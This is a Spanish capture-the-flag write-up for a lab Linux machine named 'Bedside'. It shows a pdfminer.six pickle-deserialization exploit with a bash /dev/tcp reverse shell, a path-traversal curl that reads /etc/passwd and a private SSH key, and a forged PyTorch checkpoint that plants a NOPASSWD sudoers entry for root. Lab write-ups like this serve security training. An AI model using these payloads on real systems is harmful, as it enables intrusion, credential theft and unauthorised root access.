# Máquina Bedside

#### OS: Linux
#### Tier: Medium
#### Released on: 18/7/2026
#### IP de ejemplo: 10.129.248.191

## Reconocimiento
comenzamos realizando un escaneo de puertos por tcp con `nmap`:
```
sudo nmap -sS -p- --open --min-rate 5000 -vvv -Pn -n 10.129.248.191
```
el argumento -sS indica a nmap que queremos realizar un TCP SYN "Stealth" Scan, que a diferencia de un TCP Connect Scan (-sT) no concluye el Three Way Handshake (SYN - ACK - SYN-ACK) sino que manda un RST packet al final, no cerrando la conexión, lo que en ciertos casos evita la detección y registro en logs. Además es mucho más rápido que el TCP Connect Scan.

Los resultados arrojan lo siguiente:

```
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 63
80/tcp open  http    syn-ack ttl 63
```

dos puertos abiertos: 22/SSH y 80/HTTP. 
Vamos a lanzar los scripts básicos de nmap con el argumento `-sC` y tratemos de detectar la versión para cada servicio con `-sV`. Además lo exportaremos en el formato nativo de nmap al archivo `scriptsVersion`
```
nmap -sCV -p22,80 -T4 10.129.248.191 -oN scriptsVersion
```
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68
|_http-server-header: Apache/2.4.68 (Debian)
|_http-title: Did not follow redirect to http://bedside.htb/
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
No tenemos mucha variedad de posibilidades, por lo que entaremos a enumerar el servidor web del puerto 80. Antes de entrar a la web, sin embargo, vamos a añadir el dominio `bedside.htb` al /etc/hosts para que nuestra máquina sepa cómo resolver esa IP

```
❯ sudo nano /etc/hosts
```
```
10.129.248.191 bedside.htb
```
ahora sí, entramos

![imagen](assets/bedside-front.png)


parece una página estática (las rutas llevan a `bedside.htb/#ruta`). Revisamos el código fuente con `Ctrl + u`, pero este no revela nada descriptivo, igual con whatweb, el equivalente a la extensión de navegador Wappalyzer, pero para consola.
```
❯ whatweb bedside.htb
http://bedside.htb [200 OK] Apache[2.4.68], Country[RESERVED][ZZ], Email[contact@bedside.htb], HTML5, HTTPServer[Debian Linux][Apache/2.4.68 (Debian)], IP[10.129.248.191], Title[Bedside Clinic - bedside.htb]
```

vamos a realizar fuzzing, para descubrir posibles rutas en la web, en este caso usaremos ffuf:
```
❯ ffuf -c -ic -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://bedside.htb/FUZZ -e .php,.html,.txt,.zip -t 200
```
el parámetro `-c` muestra el output colorizado, el `-ic` ignora las líneas del wordlist que empiezan por #, útil para evitar ruido con las wordlists de Seclists, con -w indicamos el diccionario de palabras que sustituimos en el placeholder `FUZZ`, justo en el campo de la URL, `-u`. Por último el parámetro `-e` indica extensiones que queremos fuzzear y el `-t` dicta el número de threads paralelos en el ataque de reconocimiento, en este caso 200.

![imagen](assets/bedside-fuzz.png)

no vemos ningún resultado que llame la atención. Probemos ahora fuzzing de Vhosts, es decir, de subdominios válidos para el dominio bedside.htb, donde el contenido puede ser diferente al de la raíz. 

Logramos esto fuzzeando por cabeceras, con el parámetro -H (header) además de una wordlist específica de subdominios
```
❯ ffuf -c -ic -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://bedside.htb -H 'Host:FUZZ.bedside.htb' -t 100
```

![imagen](assets/bedside-vhosterr.png)

vemos que salen todos los resultados "válidos", aunque solo es ruido. Podemos filtrarlo añadiendo el argumento `-fw 21` a nuestro comando. Esto filtrará aquellas respuestas con 21 palabras. 

una vez hecho este filtro deberíamos encontrar un único subdominio: research. 

Lo añadimos al /etc/hosts junto a la raíz

```
10.129.248.191 research.bedside.htb bedside.htb
```
y entramos por el navegador

![imagen](assets/bedside-research.png)

es un campo de subida de archivos, con filtro para subir únicamente `jpeg, jpg, png, bmp, tiff, dcm y pdf.` Podemos aun así tratar de subir una shell simple en php, por si el filtro estuviese roto o hubiese un mensaje de error interesante

![imagen](assets/bedside-shell.png)

no nos ha dejado subirla, pero menciona tipos de archivo que antes no listaba:  gz y zip, dos tipos de comprimidos. 

Intentemos sacar más información de la tecnología que usa este subdominio

```
❯ whatweb research.bedside.htb

http://research.bedside.htb [200 OK] Apache[2.4.68], Country[RESERVED][ZZ], HTML5, HTTPServer[Debian Linux][Apache/2.4.68 (Debian)], IP[10.129.248.191], Title[Bedside Research Portal - research.bedside.htb], X-Powered-By[pdfminer.six]
```
Esta vez sí muestra datos interesantes: La cabecera `X-Powered-By: pdfminer.six`, también visible con `curl -I`

![imagen](assets/bedside-curl.png)

podemos buscar exploits públicos para esta tecnología, aunque no tenemos la versión exacta (nada en el código fuente, wappalyzer o whatweb)

en searchsploit no hay nada registrado a fecha de hoy
```
❯ searchsploit pdfminer
Exploits: No Results
Shellcodes: No Results
Papers: No Results
```


## Initial Infiltration

sin embargo, una búsqueda rápida en internet muestra una vulnerabilidad de gran severidad (CVSS 8.6) relacionada con la subida de un PDF malicioso y de un archivo .pickle.gz, ambos aptos para subir a este portal. 

![imagen](assets/bedside-pdfminer.png)

busquemos más información de este CVE
```
Two-File Attack: An attacker uploads a malicious PDF (trigger) and a separate malicious .pickle.gz file to a known location on the target system. ⁠ The PDF references the absolute path of the pickle file in its font encoding. ⁠
```
parece que necesitamos dos archivos: un .pickle.gz que contenga nuestro payload y un pdf malicioso que lo ejecute para que el servidor lo deserialice. 

para crear el pickle usaremos un simple script que use `__reduce__` para ejecutar comandos a nivel de sistema, y con ello cree el comprimido malicioso
```
# make_pickle.py
import pickle
import gzip
import os

class RCE:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/TUN0_IP/PORT 0>&1'"
        return (os.system, (cmd,))

with gzip.open("shell.pickle.gz", "wb") as f:
    pickle.dump(RCE(), f)   
```

> en TUN0_IP debemos poner el resultado de `ip a show tun0`, mientras que para el puerto podemos usar cualquiera que no esté ya en uso. En mi caso será el 443

en cuanto al pdf, podemos pedir ayuda a un LLM, que generará un pdf válido técnicamente pero que contenga los pasos para deserializar nuestro comprimido.

> asumimos que el path donde se guardan los archivos es en /uploads/FILE. Podemos verificarlo aplicado fuzzing al subdominio, de la misma forma que lo hicimos previamente, y vemos un directorio uploads existente

```
# make_pdf.py
import requests

path = "/var/www/research.bedside.htb/uploads/shell"
hex_path = "".join(f"#{ord(c):02x}" for c in path)

pdf_content = f"""%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>
endobj
4 0 obj
<< /Length 44 >>
stream
BT
/F1 12 Tf
100 700 Td
(Malicious PDF) Tj
ET
endstream
endobj
5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /{hex_path}
/DescendantFonts [6 0 R]
>>
endobj
6 0 obj
<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /FontDescriptor 7 0 R >>
endobj
7 0 obj
<< /Type /FontDescriptor /FontName /MaliciousFont /Flags 4 /FontBBox [-1000 -1000 1000 1000] /ItalicAngle 0 /Ascent 1000 /Descent -200 /CapHeight 800 /StemV 20 >>
endobj
xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<< /Size 8 /Root 1 0 R >>
startxref
871
%%EOF
"""

with open('exploit.pdf', 'wb') as f:
    f.write(pdf_content.encode())

# Upload the trigger PDF
url = "http://research.bedside.htb/"
with open('exploit.pdf', 'rb') as f:
    r = requests.post(url, files={'uploadFile': ('exploit.pdf', f, 'application/pdf')})
    print(r.text)   
```

el script crea un exploit.pdf y lo sube directamente al campo de input de research.bedside.htb

antes de lanzarlo, hay que ejecutar make_pickle.py y subir el comprimido resultante
```
❯ python3 make_pickle.py
❯ ls
 make_pdf.py   make_pickle.py   shell.pickle.gz
```
si vemos el .pickle.gz ahí, podemos subirlo.

debería subirse sin error alguno
```
File uploaded successfully: shell.pickle.gz
```

en otra terminal escuchamos en el puerto que hayamos elegido, en mi caso 443

```
❯ sudo nc -lvnp 443
Listening on 0.0.0.0 443
```

ahora ejecutemos el make_pdf.py. Deberíamos ver el html de la página, entre el texto aparece `File uploaded successfully: exploit.pdf`

ahora esperamos en nuestro listener, y deberíamos recibir una shell como datawrangler
```
❯ sudo nc -lvnp 443
Listening on 0.0.0.0 443
Connection received on 10.129.248.191 35882
datawrangler@data-wrangler:/app$
```


para garantizar la integridad de la shell debemos estabilizarla. Como podemos ver no estamos en una tty, esto implica que al pulsar Ctrl + c o sufrir cualquier fallo en la red se cierra la shell.
```
datawrangler@data-wrangler:/app$ tty        
tty
not a tty
```
para entrar en una consola interactiva seguimos los siguientes pasos:

1. `script /dev/null -c bash` -> inicia una pseudo consola. Output esperado: Script started, output log file is '/dev/null'.
2. Pulsar Ctrl + z, esto deja la shell en el background y nos permite tratar la tty
3. tratar la tty desde nuestra shell, la que sale tras hacer el paso anterior: stty raw -echo;fg
4. escribimos `reset xterm` para resetear la terminal y obtener una xterm
```
datawrangler@data-wrangler:/app$ tty
/dev/pts/1
```
5. por último exportamos las variables de entorno TERM y SHELL, para poder limpiar la pantalla con Ctrl + l y demás funciones
```
export TERM=xterm
export SHELL=bash
```


## Lateral Movement 

por el hostname (data-wrangler) y la ausencia de comandos como ss, netstat o sudo, deduzco que estamos en un contenedor. Podemos confirmarlo listando la raíz del equipo

![imagen](assets/bedside-docker.png)

no vemos nada en /var/www ni en /opt, pero si vamos listando los directorios encontramos un archivo extraño en /tmp

![imagen](assets/bedside-tmp.png)

vemos que es un escáner de puertos en bash. El hecho de sobreescribirlo carece de utilidad, pues no es de ningún usuario que nos interese. Sin embargo podemos probar a ejecutarlo para ver si hay algún puerto interno en escucha que no era visible con nmap:
```
datawrangler@data-wrangler:/tmp$ bash portscan.sh localhost
22
80
3000
```
puerto 3000 está abierto, veamos qué ofrece, 

```
datawrangler@data-wrangler:/tmp$ curl http://localhost:3000
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Bedside Clinic - Image Viewer</title>
  <style>
<SNIP>
```

es una página nueva, si nos copiamos el html y lo vemos desde nuestro equipo no es nada destacable, solo una página en producción. Sin embargo, hay una pista al final del código:
```
Built with esm.sh/x, please uncheck \"Disable cache\" (...)
```
si buscamos qué es esm.sh vemos que "es una CDN global y gratuita diseñada para el desarrollo web moderno que permite importar paquetes de NPM directamente como módulos ES sin necesidad de pasos de construcción (build) ni instalaciones locales."

si buscamos CVEs asociados encontramos diversas menciones a LFI (Local File Inclusion) y Path Traversal. Destaca el CVE-2025-59341: "A Local File Inclusion vulnerability in URL handling (versions prior to 136) enabling unauthorized access to host filesystem files."⁠ debido a la fecha de release de la máquina. 

Si buscamos un PoC (Proof Of Concept) encontramos este comando: 
```
curl --path-as-is 'http://localhost:9999/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```
si lo adaptamos a nuestro caso (puerto 3000) quedaría así: 
```
curl --path-as-is 'http://localhost:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```

![imagen](assets/bedside-lfi.png)

funciona, entre los usuarios vemos developer, el cual no existe en el contenedor. veamos si hay un id_rsa en su carpeta de ssh en su directorio de /home
```
curl --path-as-is 'http://localhost:3000/pr/x/y@99/../../../../../../../../../../home/developer/.ssh/id_rsa?raw=1&module=1'
```
y efectivamente, vemos su clave privada. démosle el permiso 600 para que nos deje conectarnos y entremos al host real

![imagen](assets/bedside-dev.png)

podemos encontrar la user.txt en /home/developer/user.txt



## Privilege Escalation

lo primero que hacemos es listar privilegios a nivel de sudoers

```
developer@bedside:~$ sudo -l
Matching Defaults entries for developer on bedside:
    ...

User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

`developer` puede ejecutar ese script como cualquier usuario (por defecto root) sin contraseña, únicamente con esa línea de comando exacta

inspeccionando el archivo, es un script relativamente largo
```
#!/usr/bin/env python3
“””
Bedside Clinic - MONAI trainer (v0.1.0-beta)
...
“””
```
pero que da error al ejecutarlo con nuestro privilegio:

```
Traceback (most recent call last):
  File "/usr/lib/python3.13/pathlib/_local.py", line 724, in mkdir
    os.mkdir(self, mode)
    ~~~~~~~~^^^^^^^^^^^^
PermissionError: [Errno 13] Permission denied: '/datastore/checkpoints'
```
encontramos un error de permisos en /datastore, un directorio en el que el script busca algo y sobre el cual no tenemos acceso, interesante.

### Analizando el script

Leyendo el código vemos varias cosas clave:

- Al arrancar, crea (si no existen) varios directorios bajo `/datastore`: `checkpoints`, `logs`, `models`, `processed`, `raw`, `staging`.
- Promueve archivos de `staging/` a `processed/` si este último está vacío.
- Construye un `DataLoader` sobre `processed/` y entrena un modelo trivial sobre esas imágenes.
- Cada 5 runs (y al final) guarda un checkpoint `.pt` en `checkpoints/` con `torch.save`.
- Al arrancar, busca el checkpoint más reciente con `find_latest_checkpoint()` (ordenado por `mtime`) y, si existe, lo carga con `CheckpointLoader` de MONAI, que internamente llama a `torch.load()`, es decir, **deserializa un pickle sin ningún control de integridad ni de origen**.

Esto es la clave: si conseguimos escribir un `.pt` malicioso en `checkpoints/` y conseguimos que el script se ejecute con privilegios (vía el sudo de arriba), el payload del pickle se ejecuta con esos privilegios en el momento de la deserialización, antes de que corra ninguna lógica de entrenamiento.

Pero antes hay que resolver el error de permisos.

### Arreglando el problema de permisos

Desde la cuenta `datawrangler` del contenedor (la que usamos para la shell inicial) comprobamos la propiedad de `/datastore`:
datawrangler@data-wrangler:/datastore$ ls -la /datastore
drwxrwx--- 8 datawrangler dataops 4096 Dec 3 17:15 .
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 checkpoints
...

Todo pertenece a `datawrangler:dataops`, con permisos `770` — es decir, `other` no tiene ningún acceso. `developer` no pertenece al grupo `dataops`:
```
developer@bedside:~$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)
```
por eso el proceso elevado por sudo (que corre como root, pero sin heredar el grupo `dataops`) no puede ni siquiera hacer `stat()` sobre `/datastore/checkpoints`.

Como `datawrangler` es el propietario, puede abrir el árbol a `other`:
```
datawrangler@data-wrangler:/datastore$ chmod -R o+rwx /datastore
```
Con esto, tanto el proceso root-vía-sudo como el propio `developer` ganan acceso de lectura/escritura sobre todo `/datastore`.

### Segundo error: datos no soportados

Al repetir la ejecución (sin argumentos, o sudo pide contraseña):
```
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

avanza más, pero rompe en el `DataLoader`:
```
RuntimeError: LoadImage cannot find a suitable reader for file: /datastore/processed/4376e2d5-....txt.
```
El script había promovido decenas de archivos de tipos variados (`.txt`, `.dcm`, `.pdf`, etc.) desde `staging/` a `processed/`, pero cualquier archivo que no sea una imagen soportada por PIL rompe el primer batch.

Solución, desde `datawrangler` (propietario de `processed/`, puede borrar archivos sin importar quién los creó):
```
datawrangler@data-wrangler:~$ rm -f /datastore/processed/*
datawrangler@data-wrangler:~$ base64 -d <<’EOF’ > /datastore/processed/seed.png
iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=
EOF
```
Esto deja un único PNG válido de 1x1 como única muestra. Como `processed/` ya no está vacío, la promoción desde `staging/` no se vuelve a disparar.

Repetimos la ejecución y esta vez completa el entrenamiento entero:

```
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
...
2026-12-03 17:25:05,880 | INFO | Saved checkpoint: /datastore/checkpoints/checkpoint_epoch_50.pt
2026-12-03 17:25:05,884 | INFO | Saved final model: /datastore/models/final_model_20261203-172505.pt
2026-12-03 17:25:05,884 | INFO | Training completed.
```

### Explotando la deserialización insegura

Ahora que confirmamos que el flujo completo funciona, fabricamos un checkpoint malicioso. Como `developer` tiene ahora acceso de escritura a `/datastore/checkpoints` (gracias al `chmod` anterior) y `torch` disponible localmente, no necesitamos la cuenta `datawrangler` para este paso:

```python
# forge_checkpoint.py
import os, time, torch

CMD = "cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash"

class Payload:
    def __reduce__(self):
        return (os.system, (CMD,))

ckpt = {"epoch": 999, "model": Payload(), "optimizer": {}}
torch.save(ckpt, f"/datastore/checkpoints/checkpoint_epoch_{int(time.time())}.pt")
```
```
developer@bedside:~$ python3 forge_checkpoint.py
wrote /datastore/checkpoints/checkpoint_epoch_1796318910.pt
```

`find_latest_checkpoint()` ordena por `mtime`, así que este archivo recién creado queda por delante de los checkpoints de la ejecución anterior.

Disparamos la deserialización:
```
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```
`CheckpointLoader` llama a `torch.load()` sobre el checkpoint forjado **antes** de que corra ninguna lógica de entrenamiento. Al deserializar el objeto `Payload`, Python invoca `__reduce__` y ejecuta `os.system(CMD)` como root.

Comprobamos el binario SUID:
```
developer@bedside:/tmp$ ls -la /tmp/rootbash
-rwsr-xr-x 1 root root 1298416 Dec 3 17:28 /tmp/rootbash
developer@bedside:/tmp$ /tmp/rootbash -p
id
developer@bedside:/tmp$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)
```

El bit SUID está puesto, pero no eleva: `/tmp` está montado con `nosuid`, así que el kernel ignora el bit al ejecutar. Confirmable con:
```
developer@bedside:/tmp$ mount | grep ‘ /tmp ‘
tmpfs on /tmp type tmpfs (rw,nosuid,nodev,...)
```

En vez de pelear contra `nosuid`, reutilizamos la misma RCE para escribir directamente en `/etc/sudoers.d/`, que no requiere ningún binario persistente, solo que `os.system` corra una vez como root:

```python
CMD = "echo 'developer ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/99-pwn && chmod 440 /etc/sudoers.d/99-pwn"
```
Regeneramos el checkpoint malicioso con este nuevo payload y repetimos el disparo:
```
developer@bedside:~$ python3 forge_checkpoint.py
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```
Y confirmamos acceso root total:
```
developer@bedside:~$ sudo -i
root@bedside:~# id
uid=0(root) gid=0(root) groups=0(root)
```
podemos leer la flag en `/root/root.txt`.
